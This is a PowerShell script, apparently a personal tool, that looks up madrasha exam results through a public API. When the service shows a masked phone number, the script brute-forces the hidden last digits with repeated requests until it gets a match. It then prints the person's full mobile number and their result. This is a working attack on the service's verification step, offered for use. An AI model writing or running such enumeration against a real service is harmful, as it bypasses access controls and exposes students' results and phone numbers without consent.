# wifaq.ps1
# PowerShell script to find madrasha result from API.
# Handles two cases:
#   1. Validation returns a masked mobile prefix (e.g. 012345678XX) -> brute-force last 2 digits.
#   2. Validation does NOT require a mobile number -> fetch the result directly.

Clear-Host

Write-Host "=====================================" -ForegroundColor Cyan
Write-Host "   Madrasha Result Finder" -ForegroundColor Cyan
Write-Host "=====================================" -ForegroundColor Cyan
Write-Host ""

# Prompt user for input
$melhaq = Read-Host "Enter melhaq (e.g. g-1/1473)"
$class  = Read-Host "Enter class (e.g. 5)"
$years  = Read-Host "Enter year (e.g. 2025)"

Write-Host ""
Write-Host "Checking validation..." -ForegroundColor Yellow
Write-Host ""

# URL-encode melhaq
$encodedMelhaq = [System.Uri]::EscapeDataString($melhaq)

# ---- helper: does a result response contain real data? ----
function Test-HasData {
    param($resp)

    if ($null -eq $resp) { return $false }
    if ($null -eq $resp.data) { return $false }

    if ($resp.data -is [System.Array]) {
        return $resp.data.Count -gt 0
    }
    elseif ($resp.data -is [string]) {
        return -not [string]::IsNullOrWhiteSpace($resp.data)
    }
    else {
        # object / PSCustomObject with properties = real data
        $props = $resp.data.PSObject.Properties
        if ($props) { return (@($props).Count -gt 0) }
        return $true
    }
}

# ---- helper: call the result API ----
function Get-Result {
    param([string]$mobile)

    $resultUrl = "https://api.wifaqresult.com/madrasha-result?melhaq=$encodedMelhaq&class=$class&years=$years"
    if ($mobile) {
        $resultUrl += "&mobile=$mobile"
    }

    try {
        return Invoke-RestMethod -Uri $resultUrl -Method Get -ErrorAction Stop
    }
    catch {
        return $null
    }
}

# ================= Step 1: validation =================
$validationUrl = "https://api.wifaqresult.com/madrasha-validation?melhaq=$encodedMelhaq&class=$class&years=$years"

try {
    $validationResponse = Invoke-RestMethod -Uri $validationUrl -Method Get -ErrorAction Stop
}
catch {
    Write-Host "ERROR: Failed to reach validation API" -ForegroundColor Red
    Write-Host $_.Exception.Message -ForegroundColor Red
    Read-Host "Press Enter to exit"
    exit
}

# Try to extract a masked mobile prefix from anywhere in the response.
# Mask may be any digits followed by one or more X (e.g. 012345678XX, 01234567XXX).
$validationText = ($validationResponse | ConvertTo-Json -Depth 10)

$mobilePrefix = $null
$maskLength   = 2
if ($validationText -match '([0-9]{6,})(X+)') {
    $mobilePrefix = $matches[1]
    $maskLength   = $matches[2].Length
}

# ================= Step 2a: no mobile required =================
if (-not $mobilePrefix) {
    Write-Host "No mobile number required. Fetching result directly..." -ForegroundColor Yellow
    Write-Host ""

    $response = Get-Result -mobile $null

    if (Test-HasData $response) {
        Write-Host "=====================================" -ForegroundColor Green
        Write-Host "  SUCCESS!" -ForegroundColor Green
        Write-Host "=====================================" -ForegroundColor Green
        $response | ConvertTo-Json -Depth 10
    }
    else {
        Write-Host "No result found." -ForegroundColor Red
        Write-Host "Validation response was:"
        Write-Host $validationText
    }

    Write-Host ""
    Read-Host "Press Enter to exit"
    exit
}

# ================= Step 2b: brute-force masked digits =================
$maskMax = [math]::Pow(10, $maskLength) - 1
Write-Host ("Mobile prefix found: {0}{1}" -f $mobilePrefix, ('X' * $maskLength)) -ForegroundColor Green
Write-Host ("Trying all last {0} digits (0 - {1})..." -f $maskLength, $maskMax) -ForegroundColor Yellow
Write-Host ""

$found = $false
$fmt   = "{0:D$maskLength}"

for ($i = 0; $i -le $maskMax; $i++) {

    $suffix = $fmt -f $i
    $mobile = "$mobilePrefix$suffix"

    Write-Host "Trying $mobile ..."

    $response = Get-Result -mobile $mobile

    if (Test-HasData $response) {
        Write-Host ""
        Write-Host "=====================================" -ForegroundColor Green
        Write-Host "  SUCCESS!" -ForegroundColor Green
        Write-Host "  Full Mobile: $mobile" -ForegroundColor Green
        Write-Host "  Correct last $maskLength digits: $suffix" -ForegroundColor Green
        Write-Host "=====================================" -ForegroundColor Green
        $found = $true
        break
    }
}

if (-not $found) {
    Write-Host ""
    Write-Host "No matching mobile number found after trying all combinations." -ForegroundColor Red
}

Write-Host ""
Read-Host "Press Enter to exit"
